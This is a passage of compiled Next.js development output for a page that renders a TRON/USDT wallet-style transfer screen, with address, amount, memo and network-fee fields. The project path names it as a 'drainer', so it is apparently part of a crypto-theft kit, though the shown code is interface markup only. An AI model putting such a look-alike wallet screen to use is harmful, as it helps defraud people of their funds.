                            }, void 0, false, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 309,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    display: 'flex',
                                    justifyContent: 'space-between',
                                    alignItems: 'center',
                                    padding: '18px 0',
                                    borderBottom: '1px solid #f3f4f6'
                                },
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                        style: {
                                            display: 'flex',
                                            alignItems: 'center',
                                            gap: '6px'
                                        },
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                style: {
                                                    fontSize: '15px',
                                                    color: '#6b7280'
                                                },
                                                children: "Network fee"
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                lineNumber: 314,
                                                columnNumber: 17
                                            }, this),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                style: {
                                                    width: '16px',
                                                    height: '16px',
                                                    borderRadius: '50%',
                                                    background: '#1f2937',
                                                    display: 'flex',
                                                    alignItems: 'center',
                                                    justifyContent: 'center'
                                                },
                                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                    style: {
                                                        color: '#fff',
                                                        fontSize: '11px',
                                                        fontWeight: 700
                                                    },
                                                    children: "!"
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 316,
                                                    columnNumber: 19
                                                }, this)
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                lineNumber: 315,
                                                columnNumber: 17
                                            }, this)
                                        ]
                                    }, void 0, true, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 313,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                        style: {
                                            fontSize: '15px',
                                            color: '#1f2937',
                                            fontWeight: 500
                                        },
                                        children: "0.3 TRX"
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 319,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 312,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                        lineNumber: 284,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        style: {
                            flex: 1
                        }
                    }, void 0, false, {
                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                        lineNumber: 324,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        style: {
                            textAlign: 'center',
                            padding: '24px 16px 40px'
                        },
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                            style: {
                                fontSize: '15px',
                                color: '#1f2937',
                                fontWeight: 500,
                                cursor: 'pointer'
                            },
                            children: "View on block explor"
                        }, void 0, false, {
                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                            lineNumber: 328,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                        lineNumber: 327,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                lineNumber: 251,
                columnNumber: 9
            }, this)
        }, void 0, false, {
            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
            lineNumber: 250,
            columnNumber: 7
        }, this);
    }
    // ── Transfer Form ──
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["Fragment"], {
        children: [
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("style", {
                children: `
        html, body { margin: 0; padding: 0; height: 100%; }
        input[type=number]::-webkit-inner-spin-button,
        input[type=number]::-webkit-outer-spin-button { -webkit-appearance: none; margin: 0; }
        input[type=number] { -moz-appearance: textfield; }
        input::placeholder { color: #9ca3af; }
      `
            }, void 0, false, {
                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                lineNumber: 340,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("main", {
                style: {
                    minHeight: '100dvh',
                    background: '#fff',
                    fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif',
                    display: 'flex',
                    flexDirection: 'column'
                },
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    style: {
                        width: '100%',
                        maxWidth: '540px',
                        margin: '0 auto',
                        padding: '20px 16px 0',
                        boxSizing: 'border-box',
                        flex: 1,
                        display: 'flex',
                        flexDirection: 'column'
                    },
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            style: {
                                marginBottom: '20px'
                            },
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                    style: {
                                        display: 'block',
                                        fontSize: '14px',
                                        color: '#374151',
                                        marginBottom: '10px',
                                        fontWeight: 400
                                    },
                                    children: "Address or Domain Name"
                                }, void 0, false, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 367,
                                    columnNumber: 13
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    style: {
                                        display: 'flex',
                                        alignItems: 'center',
                                        border: '1.5px solid #e5e7eb',
                                        borderRadius: '12px',
                                        padding: '13px 14px',
                                        background: '#fff',
                                        overflow: 'hidden'
                                    },
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                            type: "text",
                                            value: recipientAddress,
                                            onChange: (e)=>setRecipientAddress(e.target.value),
                                            placeholder: "Address or Domain Name",
                                            style: {
                                                flex: 1,
                                                border: 'none',
                                                outline: 'none',
                                                fontSize: '15px',
                                                color: '#1f2937',
                                                background: 'transparent',
                                                fontFamily: 'inherit',
                                                minWidth: 0,
                                                lineHeight: '22px',
                                                letterSpacing: '-0.2px',
                                                padding: 0,
                                                marginRight: '8px'
                                            }
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 379,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            style: {
                                                display: 'flex',
                                                alignItems: 'center',
                                                gap: '8px',
                                                flexShrink: 0
                                            },
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                    onClick: handlePaste,
                                                    style: {
                                                        color: '#3b82f6',
                                                        fontSize: '14px',
                                                        fontWeight: 600,
                                                        cursor: 'pointer',
                                                        whiteSpace: 'nowrap'
                                                    },
                                                    children: "Paste"
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 400,
                                                    columnNumber: 17
                                                }, this),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                                    width: "18",
                                                    height: "18",
                                                    viewBox: "0 0 24 24",
                                                    fill: "#3b82f6",
                                                    style: {
                                                        flexShrink: 0
                                                    },
                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                        d: "M19 3H5c-1.1 0-2 .9-2 2v14c0 1.1.9 2 2 2h14c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm-7 3c1.66 0 3 1.34 3 3s-1.34 3-3 3-3-1.34-3-3 1.34-3 3-3zm6 12H6v-1c0-2 4-3.1 6-3.1s6 1.1 6 3.1v1z"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                        lineNumber: 408,
                                                        columnNumber: 19
                                                    }, this)
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 407,
                                                    columnNumber: 17
                                                }, this),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                                    width: "18",
                                                    height: "18",
                                                    viewBox: "0 0 24 24",
                                                    fill: "none",
                                                    stroke: "#3b82f6",
                                                    strokeWidth: "2.2",
                                                    strokeLinecap: "round",
                                                    strokeLinejoin: "round",
                                                    style: {
                                                        flexShrink: 0
                                                    },
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M3 7V5a2 2 0 012-2h2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 412,
                                                            columnNumber: 19
                                                        }, this),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M17 3h2a2 2 0 012 2v2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 413,
                                                            columnNumber: 19
                                                        }, this),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M21 17v2a2 2 0 01-2 2h-2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 414,
                                                            columnNumber: 19
                                                        }, this),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M7 21H5a2 2 0 01-2-2v-2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 415,
                                                            columnNumber: 19
                                                        }, this),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("rect", {
                                                            x: "7.5",
                                                            y: "7.5",
                                                            width: "9",
                                                            height: "9",
                                                            rx: "1.5"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 416,
                                                            columnNumber: 19
                                                        }, this)
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 411,
                                                    columnNumber: 17
                                                }, this)
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 399,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 370,
                                    columnNumber: 13
                                }, this)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                            lineNumber: 366,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            style: {
                                marginBottom: '6px'
                            },
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                    style: {
                                        display: 'block',
                                        fontSize: '14px',
                                        color: '#374151',
                                        marginBottom: '10px',
                                        fontWeight: 400
                                    },
                                    children: "Amount"
                                }, void 0, false, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 424,
                                    columnNumber: 13
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    style: {
                                        display: 'flex',
                                        alignItems: 'center',
                                        border: '1.5px solid #e5e7eb',
                                        borderRadius: '12px',
                                        padding: '14px 14px',
                                        background: '#fff',
                                        gap: '10px'
                                    },
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                            type: "number",
                                            inputMode: "decimal",
                                            placeholder: "Amount",
                                            value: amount,
                                            onChange: (e)=>setAmount(e.target.value),
                                            style: {
                                                flex: 1,
                                                border: 'none',
                                                outline: 'none',
                                                fontSize: '15px',
                                                color: '#1f2937',
                                                background: 'transparent',
                                                fontFamily: 'inherit',
                                                minWidth: 0,
                                                lineHeight: '20px',
                                                padding: 0
                                            }
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 436,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            style: {
                                                display: 'flex',
                                                alignItems: 'center',
                                                gap: '10px',
                                                flexShrink: 0
                                            },
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                    style: {
                                                        fontSize: '14px',
                                                        color: '#6b7280',
                                                        fontWeight: 500
                                                    },
                                                    children: "USDT"
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 456,
                                                    columnNumber: 17
                                                }, this),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                    style: {
                                                        color: '#3b82f6',
                                                        fontSize: '14px',
                                                        fontWeight: 600,
                                                        cursor: 'pointer'
                                                    },
                                                    children: "Max"
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 457,
                                                    columnNumber: 17
                                                }, this)
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 455,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 427,
                                    columnNumber: 13
                                }, this)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                            lineNumber: 423,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            style: {
                                fontSize: '13px',
                                color: '#9ca3af',
                                marginBottom: '20px',
                                paddingLeft: '2px'
                            },
                            children: [
                                "= $",
                                amount ? (parseFloat(amount) || 0).toFixed(2) : ''
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                            lineNumber: 463,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                    style: {
                                        display: 'block',
                                        fontSize: '14px',
                                        color: '#374151',
                                        marginBottom: '10px',
                                        fontWeight: 400
                                    },
                                    children: "Memo"
                                }, void 0, false, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 469,
                                    columnNumber: 13
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    style: {
                                        display: 'flex',
                                        alignItems: 'center',
                                        border: '1.5px solid #e5e7eb',
                                        borderRadius: '12px',
                                        padding: '14px 14px',
                                        background: '#fff',
                                        gap: '10px'
                                    },
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                            type: "text",
                                            value: memo,
                                            onChange: (e)=>setMemo(e.target.value),
                                            placeholder: "",
                                            style: {
                                                flex: 1,
                                                border: 'none',
                                                outline: 'none',
                                                fontSize: '15px',
                                                color: '#1f2937',
                                                background: 'transparent',
                                                fontFamily: 'inherit',
                                                minWidth: 0,
                                                lineHeight: '20px',
                                                padding: 0
                                            }
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 481,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            style: {
                                                display: 'flex',
                                                alignItems: 'center',
                                                gap: '10px',
                                                flexShrink: 0
                                            },
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                                    width: "18",
                                                    height: "18",
                                                    viewBox: "0 0 24 24",
                                                    fill: "none",
                                                    stroke: "#9ca3af",
                                                    strokeWidth: "2",
                                                    strokeLinecap: "round",
                                                    strokeLinejoin: "round",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M3 7V5a2 2 0 012-2h2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 502,
                                                            columnNumber: 19
                                                        }, this),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M17 3h2a2 2 0 012 2v2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 503,
                                                            columnNumber: 19
                                                        }, this),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                            d: "M21 17v2a2 2 0 01-2 2h-2"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                            lineNumber: 504,
                                                            columnNumber: 19
                                                        }, this),
